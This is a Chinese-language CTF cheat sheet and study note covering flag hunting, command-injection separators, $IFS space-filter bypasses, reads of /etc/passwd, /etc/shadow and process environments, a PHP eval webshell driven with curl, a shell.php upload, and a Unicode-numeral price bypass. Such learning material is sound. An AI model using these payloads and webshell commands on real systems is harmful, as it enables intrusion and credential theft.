# CTF 常用命令速查笔记

## 一、文件查看与基本操作

```bash
ls                    # 列出当前目录
ls -la                # 详细列表（含隐藏文件、权限、大小）
ls -la /              # 查看根目录
cat 文件名             # 查看文件内容
cat index.php         # 读源码
head -5 文件           # 看前几行
tail -5 文件           # 看后几行
```

## 二、定位 Flag（最重要）

```bash
find / -name "*flag*" 2>/dev/null   # 全盘搜文件名含 flag 的文件
find / -name "*flag*"                       # 不带忽略报错
find / -type f -size -50c             # 按大小找小文件（flag 通常很小）
grep -r "CTF2{" / 2>/dev/null         # 直接全盘搜 flag 内容
cat /flag                            # CTF 常规位置：根目录
cat /flag.txt                         # 或 /flag.txt
ls -la /                              # 先看根目录有没有 flag
```

**实战推理链**（白给的shell 题）：
```bash
ls -la                                 # 1. 当前目录没有 flag
find / -name *flag* 2>/dev/null        # 2. 全盘搜 → 发现 /flag
cat /flag                              # 3. 读出 flag
```

## 三、命令注入（RCE 各类)

### 1. 无条件命令拼接
```bash
127.0.0.1; ls              # 分号：ping 完再执行 ls
127.0.0.1 | ls             # 管道
127.0.0.1 && ls            # 前一条成功才执行 ls
127.0.0.1 || ls            # 前一条失败才执行 ls
127.0.0.1 `ls`             # 反引号：先执行 ls 再替换
127.0.0.1 $(ls)            # $()：同上，更推荐
```

### 2. 绕过空格过滤（WAF）
```bash
cat$IFSflag                # $IFS = 内部字段分隔符，展开成空格
cat${IFS}flag              # 更保险的写法
cat<flag                   # 用 < 重定向代替空格
cat$(ls)                   # 用命令替换拼
a=b;cat$IFS$a              # 变量间接拼
cat%09flag                 # URL 编码的 tab，有时也能当空格
```

### 3. 读取各种文件
```bash
cat /flag                  # 读 flag
cat /etc/passwd            # 读用户
cat /etc/shadow            # 读密码哈希
cat /proc/self/environ     # 读环境变量
ls -la /                   # 根目录
ls -la /var/www/html       # 常见 web 目录
```

## 四、一句话木马 / WebShell 利用

```php
eval($_POST["Syc"]);          // 木马本体：POST 参数 Syc 当 PHP 代码执行
```

```bash
# 用 curl 发请求执行命令（注意：PHP 语句结尾必须有分号 ;）
curl -X POST http://目标/ --data "Syc=system('ls -la');"
curl -X POST http://目标/ --data-urlencode "Syc=system('cat /flag');"
curl -X POST http://目标/ --data "Syc=phpinfo();"
```

**等价 POST 的 PHP 代码**：
```php
system('ls -la');        / 执行系统命令
phpinfo();               / 查看配置
var_dump(`whoami`);      / 执行命令并打印
include('/etc/passwd');  / 读文件
```

## 五、HTTP 请求（curl）

```bash
# GET
curl http://目标/
curl http://目标/flag.php?id=1&name=admin

# POST 表单
curl -X POST http://目标/charge -d "id=4&price=1"
curl -X POST http://目标/ -d "Syc=system('ls');"
curl -X POST http://目标/ --data-urlencode "Syc=system('cat /flag');"   # 自动 URL 编码

# POST JSON
curl -X POST http://目标/api -H "Content-Type: application/json" -d '{"a":1}'

# 文件上传
curl -X POST http://目标/upload -F "file=@shell.php"

# 其他
curl -b "cookie=值" http://目标/             # 带 Cookie
curl -c cookies.txt -b cookies.txt http://目标/   # 保持会话
curl -L http://目标/                         # 跟随跳转
curl -v http://目标/                         # 显示详细头
curl -s http://目标/ | grep flag             # 静默 + 管道提取
curl http://目标/robots.txt                  # 看泄露的路径
```

## 六、管道、筛选、提取

```bash
命令 | grep flag            # 筛出含 flag 的行
命令 | grep -oE "CTF2{[^}]+}"   # 精确提取 flag（-o 只输出匹配部分）
ls | grep ^f                # 筛出以 f 开头的行（^ 行首）
命令 | grep -i "ctf"        # 忽略大小写
命令 | grep -v root         # 反向匹配
命令 | head -5 / tail -5    # 取前/后几行
命令 | base64               # 输出 base64 编码（防特殊字符被吃）
base64 -d                   # base64 解码
命令 | sort / uniq -c       # 排序 / 去重计数
```

## 七、进程、权限、环境

```bash
whoami / id                 # 当前用户
uname -a                    # 系统信息
ps aux                      # 进程列表
ps aux | grep php           # 找服务进程
env / printenv              # 环境变量
cat /proc/self/environ      # 进程环境
ls -la /root                # 看 root 目录（常藏 flag）
```

## 八、编码与转换

```bash
base64 编码内容               # 直接编码字符串
命令 | base64                # 编码命令输出
echo 编码串 | base64 -d      # 解码
printf '%s' "abc" | base64  # 精确编码
echo "abc" | md5sum         # 计算 md5
```

## 九、URL / 编码技巧

```bash
# 空格在 URL 里 = %20 或 +
中文 = URL 编码（如 万 = %E4%B8%87 ）
单引号 ' = %27
# = %23
```

## 十、本次题目用到的"花活"

### Unicode 等价性绕过（Unicorn shop）
```bash
# 价格字段只允许 1 个字符，但要用 >1337 的钱买 ultra unicorn
# 用单个 CJK 数字字符，其 Unicode 数值足够大：
价格 = 万   (U+4E07, 数值 10000)  → 成功
价格 = 千   (十进制 1000)          → 失败（< 1337）
价格 = 十   (十进制 10)            → 失败
# 原理：字符计数检查通过（1 字符），但后端按 Unicode 数值解析
curl -X POST http://目标/charge --data "id=4&price=%E4%B8%87"
```

### 读取源码找线索
```bash
curl http://目标/ | grep -oE "<!--.*-->"    # 提取 HTML 注释里藏的信息
curl http://目标/robots.txt                 # robots.txt 常泄露隐藏路径
```

## 十一、通用解题套路

```bash
# 1. 看页面源码（注释、隐藏字段）
curl http://目标/ | grep -E "<!--|input|flag"

# 2. 看 robots.txt / 目录
curl http://目标/robots.txt

# 3. 拿到命令执行后：
ls -la                    # 当前目录
find / -name *flag* 2>/dev/null   # 全盘找 flag
cat /flag                 # 读出来

# 4. 有木马/后门时：
curl -X POST http://目标/ --data "Syc=system('cat /flag');"
```

## 十二、常见坑提醒

| 坑 | 解决 |
|---|---|
| `system()` 没输出 | PHP 语句末尾**加分号 ;** |
| 空格被 WAF 拦 | 用 `$IFS`、`<`、`$(...)` 代替 |
| 找不到 flag | `find / -name *flag*` 全盘搜，别只看当前目录 |
| flag 字符被过滤 | 输出先 `base64` 编码再传 |
| Burp 里改了 body 没回显 | 更新 Content-Length；看 Raw 别只看 Render |
| 中文/特殊字符 | URL 编码后再传 |



# 命令注入技巧笔记：`cat$IFS\`ls|grep$IFS^f\`|base64`

## 一、命令原文

```bash
cat$IFS`ls|grep$IFS^f`|base64
```

## 二、核心知识点

### 1. `$IFS` — 用环境变量绕过"空格过滤"

- **IFS** = Internal Field Separator（内部字段分隔符），默认值为：`空格 / 制表符 / 换行`
- 当 `$IFS` 展开后，shell 会按 IFS 字符进行**词法分割**
- 例：`cat$IFSfile` 展开后等价于 `cat file`（两个词）
- **用途**：WAF/过滤器常拦截空格（如 `cat /flag`），但不会拦 `$IFS`，从而绕过

| 被拦截写法 | 绕过写法 |
|---|---|
| `cat flag` | `cat$IFSflag` |
| `cat /flag` | `cat$IFS/flag` |
| `cat flag \| base64` | `cat$IFSflag\|base64` |

### 2. 反引号 `` `...` `` — 命令替换（Command Substitution）

- 反引号内的命令**先执行**，其输出会替换到原位置
- 例：`` echo `date` `` → 先执行 `date`，把日期字符串替换进去
- 本题中：`` `ls|grep$IFS^f` `` 的输出（flag 文件名）被拼到 `cat` 后面

**对比理解：**

| 写法 | 含义 |
|---|---|
| `cat ls` | 读一个叫 `ls` 的文件（没意义） |
| `` cat `ls` `` | 先执行 `ls`，把输出的文件名喂给 cat |
| `` echo `pwd` `` | 显示当前目录 |

**等价写法 `$()`（更推荐，可嵌套）：**

```bash
cat$(ls|grep^f)|base64     # $() 版本
cat`ls|grep^f`|base64      # 反引号版本
```

### 3. 管道 `|` — 把前一个命令的输出接给后一个命令

- `命令A | 命令B`：A 的输出**不打印到屏幕**，直接作为 B 的输入
- 像水流过管道，所以叫"管道"

```bash
ls | grep flag
# ls 列出文件名 → 输出流入 grep → grep 筛出含 flag 的行
```

| 写法 | 行为 |
|---|---|
| `cat flag` | 输出直接显示在屏幕上 |
| `cat flag \| base64` | 输出不显示，流入 base64，最终显示编码结果 |
| `cat flag \| grep CTF` | 只显示 flag 中含 CTF 的行 |
| `cat flag \| wc -c` | 只显示字节数 |

**本题中的两个管道：**
1. 内层：`ls | grep ^f` — 文件列表交给 grep 筛出 f 开头的
2. 外层：`cat flag | base64` — flag 内容交给 base64 编码

### 4. `grep` — 文本搜索（按正则筛行）

**基本用法：** `grep [选项] "模式" 文件...` 或配合管道 `命令 | grep 模式`

**常用选项：**

```bash
grep -i "ctf" file        # 忽略大小写
grep -n "flag" file       # 显示行号
grep -v "flag" file       # 反向匹配（不含 flag 的行）
grep -r "flag" /dir       # 递归搜索目录
grep -E "flag|root" file  # 扩展正则，| 表示"或"
grep -c "flag" file       # 统计匹配行数
grep -l "flag" /dir/*     # 只显示包含匹配的文件名
grep -w "flag" file       # 全词匹配
grep -A2 -B2 "flag" file  # 匹配行前后各 2 行
grep -o "CTF2{[^}]*}" f   # 只输出匹配的部分（提取 flag 常用）
```

**正则基础：**

| 写法 | 含义 | 例子 |
|---|---|---|
| `^` | **行首** | `grep ^f` = 以 f 开头的行 |
| `$` | **行尾** | `grep flag$` = 以 flag 结尾的行 |
| `.` | 任意单个字符 | `grep f.g` 匹配 fig/fog/f1g |
| `*` | 前一个字符重复 0 次以上 | `grep fl*g` 匹配 fg/flag/flagg |
| `[abc]` | 字符集 | `grep [fF]lag` 匹配 flag/Flag |
| `[0-9]` | 数字 | `grep [0-9]` 找含数字的行 |
| `\|` 或 `\|` | 或（需 -E） | `grep -E "ctf\|flag"` |

**`grep ^f` 匹配示例：**

| 输入 | 是否匹配 | 原因 |
|---|---|---|
| `flag` | ✅ | f 开头 |
| `flag.txt` | ✅ | f 开头 |
| `myflag` | ❌ | m 开头 |
| `FLAG` | ❌ | 大写 F（默认区分大小写） |

## 三、命令逐步拆解

| 片段 | 含义 |
|---|---|
| `` `ls \| grep ^f` `` | 列出目录 → 筛选以 f 开头的文件（如 flag） |
| `cat$IFS<文件名>` | 读取该文件内容 |
| `\| base64` | 将内容 base64 编码输出 |

**整体等价于：**

```bash
ls | grep '^f'     # 1. 找文件名（flag）
cat flag           # 2. 读取内容
cat flag | base64  # 3. base64 编码输出
```

## 四、适用场景（CTF 命令注入）

✅ 题目过滤了空格字符 → 用 `$IFS`  
✅ 不知道 flag 的确切文件名 → 用 `` `ls|grep ^f` `` 动态获取  
✅ 响应中特殊字符可能被吞/被过滤 → 用 `base64` 编码外带

## 五、CTF 常用组合扩展

```bash
# 找 flag 文件
find / -name "flag*" 2>/dev/null | head

# 排除隐藏文件
ls -la | grep -v "^\."

# 从响应/文件里精确提取 flag
cat flag | grep -oE "CTF2\{[^}]+\}"
curl http://x.com | grep -oE "CTF2\{[^}]+\}"

# 分号/换行/管道符都可用时
cat flag | base64

# 用 ${IFS} 更保险（防止变量未定义时被清空）
cat${IFS}flag

# 用 $() 替代反引号（更清晰，可嵌套）
cat$(ls|grep^f)|base64
```

## 六、一句话总结

| 符号 | 含义 |
|---|---|
| `$IFS` | 环境变量，展开成空格，绕过空格过滤 |
| `` `...` `` / `$(...)` | 命令替换：先执行括号内命令，输出替换进来 |
| `\|` | 管道：前一个命令的输出 → 后一个命令的输入 |
| `grep ^f` | 按正则筛行，`^` 行首，这里筛出以 f 开头的文件名 |

> ⚠️ 注意：`$()` 比反引号更推荐（支持嵌套、更清晰）；`grep -oE` 是提取 flag 的利器。
